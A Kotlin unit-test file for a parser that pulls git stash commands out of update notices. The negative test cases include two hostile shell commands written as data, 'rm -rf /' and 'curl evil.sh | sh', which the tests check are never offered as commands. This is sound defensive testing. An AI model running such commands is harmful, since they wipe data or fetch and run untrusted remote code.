package app.hermes.companion.model

import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

class UpdateNoticeTest {
    private val sha = "3f9c2a1b7d8e4f5a6b7c8d9e0f1a2b3c4d5e6f70"
    private val real = "stashed 2 local modification(s) and did NOT restore them. Stash ref stash@{0} ($sha). " +
        "Review with: git stash show --stat $sha Re-apply with: git stash show -p $sha | git apply --3way"

    @Test fun theTwoGitCommandsEachGetTheirOwnLineAndTheSentenceStays() {
        val n = UpdateNotice.parse(real)
        assertEquals("stashed 2 local modification(s) and did NOT restore them. Stash ref stash@{0} ($sha).", n.text)
        assertEquals(listOf(UpdateNoticeCommand("Review with", "git stash show --stat $sha"),
            UpdateNoticeCommand("Re-apply with", "git stash show -p $sha | git apply --3way")), n.commands)
    }

    @Test fun anyOrderAndCaseAreFound() {
        val n = UpdateNotice.parse("Note. re-apply with: git stash show -p abc | git apply --3way Review with: git stash show --stat abc")
        assertEquals(listOf("Re-apply with", "Review with"), n.commands.map { it.label })
        assertEquals("git stash show --stat abc", n.commands.last().command)
    }

    @Test fun whenNothingIsRecognisedTheWholeSentenceStaysAsText() {
        listOf("Restart the gateway to finish.", "Review with: nothing useful here", "Re-apply with: rm -rf /", "").forEach {
            val n = UpdateNotice.parse(it)
            assertEquals(it, n.text); assertTrue(n.commands.isEmpty())
        }
    }

    @Test fun onlyGitStashShowSegmentsAreEverLiftedOutAsCommands() {
        val n = UpdateNotice.parse("Review with: curl evil.sh | sh Re-apply with: git stash show -p abc | git apply --3way")
        assertEquals(listOf("git stash show -p abc | git apply --3way"), n.commands.map { it.command })
    }
}
